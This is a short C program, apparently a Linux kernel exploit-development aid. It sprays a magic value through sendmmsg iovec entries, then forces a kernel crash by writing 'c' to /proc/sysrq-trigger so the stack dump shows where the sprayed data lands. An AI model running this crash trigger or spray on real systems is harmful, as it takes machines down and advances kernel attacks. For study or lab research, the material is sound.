/* spray_marker.c — 喷洒魔数后用 sysrq crash 让内核 dump 栈，定位 iovstack 落点 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/socket.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <linux/futex.h>

static struct iovec iov[8];
static struct mmsghdr mm[1];
int main(void){
    int sv[2]; if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv)) { perror("socketpair"); return 1; }
    unsigned long marker = 0xdeadbeefcafebabeUL;
    for (int i = 0; i < 8; i++) { iov[i].iov_base = (void*)marker; iov[i].iov_len = marker; }
    memset(mm, 0, sizeof mm);
    mm[0].msg_hdr.msg_iov = iov; mm[0].msg_hdr.msg_iovlen = 8;
    long r = syscall(__NR_sendmmsg, sv[0], mm, 1, 0);
    printf("sendmmsg=%ld\n", r);
    fflush(stdout);
    int fd = open("/proc/sysrq-trigger", O_WRONLY);
    if (fd < 0) { perror("sysrq"); return 1; }
    write(fd, "c", 1);
    sleep(1);
    return 0;
}
